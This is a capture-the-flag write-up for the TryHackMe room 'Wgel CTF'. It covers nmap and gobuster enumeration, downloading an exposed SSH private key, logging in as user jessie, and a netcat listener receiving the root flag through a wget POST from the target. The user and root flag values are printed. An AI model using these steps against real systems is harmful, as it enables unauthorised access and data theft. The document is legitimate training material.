# TryHackMe-Wgel-CTF

Wgel CTF is an easy-rated TryHackMe room targeting a single Ubuntu web server. The goal is to gain an initial shell as a low-privileged user and escalate to root, capturing a user flag and a root flag along the way.

Target machine: 10.48.184.71 
Attack box: 10.48.173.11
Attack path summary:
1.	Nmap scan reveals SSH (22) and HTTP (80)
2.	Directory brute-forcing finds a /sitemap path
3.	An HTML comment in the page source hints at a careless update, leading to an exposed .ssh/id_rsa private key
4.	The private key is used to SSH in as user jessie
5.	The user flag is found in ~/Documents/user_flag.txt
6.	Privilege escalation (root flag) is covered in the next section

Reconnaissance
An Nmap service scan against the target found two open ports:
nmap -sC -sV 10.48.184.71

<img width="724" height="421" alt="image" src="https://github.com/user-attachments/assets/c4ff8ba9-c26e-4cd4-8f10-821b69fd39c3" />

Port	State	Service	Version
22/tcp	open	ssh	OpenSSH 7.2p2 Ubuntu 4ubuntu2.8
80/tcp	open	http	Apache httpd 2.4.18 (Ubuntu), default page

The HTTP service returned the stock "Apache2 Ubuntu Default Page", giving no immediate clues, so the next step was directory enumeration.


Enumeration

Gobuster was run against the web root to discover hidden directories:
gobuster dir -u http://10.48.184.71 -w /usr/share/dirb/wordlists/common.txt

<img width="704" height="454" alt="image" src="https://github.com/user-attachments/assets/77d7c4c2-203e-4039-afeb-2a094f581d89" />

This surfaced a /sitemap directory (HTTP 301 redirect), which was then enumerated the same way:

gobuster dir -u http://10.48.184.71/sitemap -w /usr/share/dirb/wordlists/common.txt

<img width="771" height="500" alt="image" src="https://github.com/user-attachments/assets/93cf09d6-2fd0-4b9d-b612-6f33435b4a6f" />


Path	Status
/sitemap/.ssh	301
/sitemap/css	301
/sitemap/fonts	301
/sitemap/images	301
/sitemap/index.html	200
/sitemap/js	301

The /sitemap/.ssh directory stood out immediately as a strong lead an exposed SSH-related folder on a public web server.

Initial Access
Viewing the page source of /sitemap (view-source:http://10.48.184.71/sitemap/) revealed an HTML comment left behind by a developer:
<!-- Jessie don't forget to update the webiste -->

<img width="715" height="473" alt="image" src="https://github.com/user-attachments/assets/8ed151eb-2db0-4196-979c-6b806b2c5594" />


This named a user, Jessie, and matched the /sitemap/.ssh directory found during enumeration. Browsing directly to that path's private key file confirmed it was exposed:

http://10.48.184.71/sitemap/.ssh/id_rsa

<img width="619" height="364" alt="image" src="https://github.com/user-attachments/assets/2789d17a-9731-46c2-9100-dd0bb5031350" />

The RSA private key was downloaded, permissions were fixed, and it was used to SSH in as jessie:
wget http://10.48.184.71/sitemap/.ssh/id_rsa
chmod 600 id_rsa
ssh -i id_rsa jessie@10.48.184.71

<img width="625" height="376" alt="image" src="https://github.com/user-attachments/assets/29535712-f812-4f3f-ad18-8eb79ad0c05c" />

This logged in successfully to the box as user jessie (Ubuntu 16.04.6 LTS, hostname CorpOne).

User Flag

Once authenticated as jessie, the flag was located under the Documents folder:
whoami
cd ~/Documents
ls
cat user_flag.txt

<img width="624" height="140" alt="image" src="https://github.com/user-attachments/assets/fff1d6b9-685c-43a4-845a-248f1fc1f0f0" />

User flag: 057c67131c3d5e42dd5cd3075b198ff6

Privilege Escalation (Root)
A later screenshot catches a netcat listener on the attack box receiving an inbound HTTP POST from the target, apparently triggered by a root-owned process or cron job running wget against the attacker's listener:

nc -nvlp 4444
Listening on 0.0.0.0 4444
Connection received on 10.48.184.71 37146
POST / HTTP/1.1
User-Agent: Wget/1.17.1 (linux-gnu)
...

b1b968b37519ad1daa6408188649263d

<img width="626" height="371" alt="image" src="https://github.com/user-attachments/assets/7eb0f659-86b6-4fd0-abc0-e9ee334b27a1" />

